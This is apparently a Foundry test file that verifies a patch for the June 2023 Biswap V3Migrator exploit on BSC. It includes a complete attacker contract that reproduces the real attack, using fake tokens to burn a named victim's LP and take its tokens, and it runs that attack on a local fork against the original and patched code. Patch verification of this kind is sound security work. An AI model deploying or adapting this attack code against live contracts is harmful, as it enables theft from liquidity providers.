// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";
import {V3Migrator, IBiswapFactoryV3, FakeToken, FakePair} from "./Biswap_exp.sol";

// Patch verification for the Biswap V3Migrator exploit (BSC, June 2023).
//
// The fix (patch/fix.diff): migrate() pulls the LP it burns from msg.sender instead of
// from the caller-supplied params.recipient. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-06-Biswap_exp --match-path test/Biswap_patch.sol -vv

interface IV3MigratorView {
    function liquidityManager() external view returns (address);
    function getPoolState(address tokenX, address tokenY, uint16 fee)
        external
        view
        returns (int24 currentPoint, int24 leftTick, int24 rightTick);
}

V3Migrator constant MIGRATOR = V3Migrator(0x839b0AFD0a0528ea184448E890cbaAFFD99C1dbf);
IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x63b30de1A998e9E64FD58A21F68D323B9BcD8F85);
address constant VICTIM = 0x2978D920a1655abAA315BAd5Baf48A2d89792618;
IBiswapFactoryV3 constant FACTORY_V3 = IBiswapFactoryV3(0x7C3d53606f9c03e7f54abdDFFc3868E1C5466863);

/// The attack from test/Biswap_exp.sol (testExploit), moved into its own contract so it
/// can run against both versions. Same calls, same parameters.
contract BiswapAttacker {
    function run() external {
        //0. Preparations: create pool for fake tokens and transfer fake tokens to the migrator
        FakeToken fakeToken0 = new FakeToken();
        FakeToken fakeToken1 = new FakeToken();
        FakePair fakePair = new FakePair();
        FACTORY_V3.newPool(address(fakeToken1), address(fakeToken0), 150, 1);
        fakeToken0.transfer(address(MIGRATOR), 1e9 * 1e18);
        fakeToken1.transfer(address(MIGRATOR), 1e9 * 1e18);

        uint256 liquidityValue = PAIR.balanceOf(VICTIM);
        IERC20 token0 = IERC20(PAIR.token0());
        IERC20 token1 = IERC20(PAIR.token1());

        //1. Burn victim's LP token and add liquidity with fake tokens
        V3Migrator.MigrateParams memory params = V3Migrator.MigrateParams(
            address(PAIR),
            liquidityValue,
            address(fakeToken1),
            address(fakeToken0),
            150,
            10_000,
            20_000,
            0,
            0,
            VICTIM,
            block.timestamp + 1 minutes,
            false
        );
        MIGRATOR.migrate(params);

        uint256 token0Balance = token0.balanceOf(address(MIGRATOR));
        uint256 token1Balance = token1.balanceOf(address(MIGRATOR));
        fakePair.update(token0Balance, token1Balance);

        //2. Steal tokens
        fakePair.transfer(address(this), 1e9 * 1e18);
        fakePair.approve(address(MIGRATOR), 1e9 * 1e18);
        V3Migrator.MigrateParams memory params2 = V3Migrator.MigrateParams(
            address(fakePair),
            liquidityValue,
            address(token0),
            address(token1),
            800,
            10_000,
            20_000,
            0,
            0,
            address(this),
            block.timestamp + 1 minutes,
            false
        );
        MIGRATOR.migrate(params2);
    }
}

contract BiswapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x839b0afd0a0528ea184448e890cbaaffd99c1dbf.hex";

    IERC20 token0; // 0x2170…F8 (Binance-Peg ETH; the write-up calls it BTCB)
    IERC20 token1; // BSC-USD

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_554_461);
        token0 = IERC20(PAIR.token0());
        token1 = IERC20(PAIR.token1());
        vm.label(address(MIGRATOR), "V3Migrator");
        vm.label(address(PAIR), "BiswapPair");
        vm.label(VICTIM, "victim");
    }

    /// The fork state already has code at this test contract's first CREATE address (the
    /// original run's FakeToken), so the attacker is deployed with CREATE2. The salt is the
    /// first one for which the attacker's two FakeTokens come out in the order the original
    /// run had (fakeToken1 < fakeToken0), because newPool(fakeToken1, fakeToken0, ...)
    /// requires tokenX < tokenY.
    function _deployAttacker() internal returns (BiswapAttacker) {
        bytes32 initHash = keccak256(type(BiswapAttacker).creationCode);
        for (uint256 i = 0;; ++i) {
            address a = vm.computeCreate2Address(bytes32(i), initHash, address(this));
            if (a.code.length != 0) continue;
            if (vm.computeCreateAddress(a, 2) < vm.computeCreateAddress(a, 1)) {
                return new BiswapAttacker{salt: bytes32(i)}();
            }
        }
    }

    function _applyPatch() internal {
        vm.etch(address(MIGRATOR), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The V3 range the original attack minted into on the real token0/BSC-USD fee-800 pool
    /// (points 10,000-20,000, below the current point 75,509, so only BSC-USD is deposited
    /// and the token0 side comes back as a refund). The fork state is a sparse dump of the
    /// original run, so the honest flows reuse the pool range that run already touched.
    int24 constant PL = 10_000;
    int24 constant PR = 20_000;

    /// Control: the original migrator burns the victim's LP and refunds the token0 side to the attacker.
    function test_vulnerable_victimLpDrained() public {
        uint256 victimLp = PAIR.balanceOf(VICTIM);
        BiswapAttacker attacker = _deployAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: victim LP before", victimLp, 18);
        emit log_named_decimal_uint("vulnerable: victim LP after", PAIR.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker token0", token0.balanceOf(address(attacker)), 18);
        assertGt(victimLp, 0);
        assertEq(PAIR.balanceOf(VICTIM), 0, "victim LP burned");
        assertGt(token0.balanceOf(address(attacker)), 28e18, "attacker receives the victim's token0");
    }

    /// The same attack against the patched migrator reverts; the victim keeps its LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimLp = PAIR.balanceOf(VICTIM);
        uint256 pairT0 = token0.balanceOf(address(PAIR));
        uint256 pairT1 = token1.balanceOf(address(PAIR));
        BiswapAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("ds-math-sub-underflow"));
        attacker.run();

        emit log_named_decimal_uint("patched: victim LP after", PAIR.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker token0", token0.balanceOf(address(attacker)), 18);
        assertEq(PAIR.balanceOf(VICTIM), victimLp, "victim keeps all its LP");
        assertGe(IERC20(address(PAIR)).allowance(VICTIM, address(MIGRATOR)), victimLp, "victim's approval is untouched");
        assertEq(token0.balanceOf(address(attacker)), 0, "attacker gets no token0");
        assertEq(token1.balanceOf(address(attacker)), 0, "attacker gets no token1");
        assertEq(token0.balanceOf(address(PAIR)), pairT0, "pair reserves untouched");
        assertEq(token1.balanceOf(address(PAIR)), pairT1, "pair reserves untouched");
    }

    /// The patch keeps the migrator working: the LP owner migrates its own LP into the real V3 pool.
    function test_patched_ownerMigratesOwnLp() public {
        _applyPatch();
        uint256 victimLp = PAIR.balanceOf(VICTIM);
        address lm = IV3MigratorView(address(MIGRATOR)).liquidityManager();
        uint256 nftsBefore = IERC721(lm).balanceOf(VICTIM);
        uint256 t0Before = token0.balanceOf(VICTIM);
        uint256 t1Before = token1.balanceOf(VICTIM);

        V3Migrator.MigrateParams memory params = V3Migrator.MigrateParams(
            address(PAIR),
            victimLp,
            address(token0),
            address(token1),
            800,
            PL,
            PR,
            0,
            0,
            VICTIM,
            block.timestamp + 1 minutes,
            false
        );
        vm.prank(VICTIM);
        (uint256 refund0, uint256 refund1) = MIGRATOR.migrate(params);

        emit log_named_decimal_uint("owner: LP migrated", victimLp, 18);
        emit log_named_decimal_uint("owner: refund0", refund0, 18);
        emit log_named_decimal_uint("owner: refund1", refund1, 18);
        assertEq(PAIR.balanceOf(VICTIM), 0, "LP burned");
        assertEq(IERC721(lm).balanceOf(VICTIM), nftsBefore + 1, "owner receives the V3 position NFT");
        assertEq(token0.balanceOf(VICTIM), t0Before + refund0, "dust refunded to the owner");
        assertEq(token1.balanceOf(VICTIM), t1Before + refund1, "dust refunded to the owner");
        assertEq(token0.balanceOf(address(MIGRATOR)), 0, "migrator keeps nothing");
        assertEq(token1.balanceOf(address(MIGRATOR)), 0, "migrator keeps nothing");
    }

    /// A third party migrating its own LP cannot touch the victim's LP, even naming the victim as recipient.
    function test_patched_callerPaysWithOwnLp() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 10e18;
        vm.prank(VICTIM);
        PAIR.transfer(alice, amount);
        uint256 victimLp = PAIR.balanceOf(VICTIM);
        vm.prank(alice);
        PAIR.approve(address(MIGRATOR), amount);

        V3Migrator.MigrateParams memory params = V3Migrator.MigrateParams(
            address(PAIR), amount, address(token0), address(token1), 800, PL, PR, 0, 0, VICTIM,
            block.timestamp + 1 minutes, false
        );
        vm.prank(alice);
        MIGRATOR.migrate(params);
        assertEq(PAIR.balanceOf(alice), 0, "alice's LP is the one migrated");
        assertEq(PAIR.balanceOf(VICTIM), victimLp, "victim's LP untouched");
    }
}
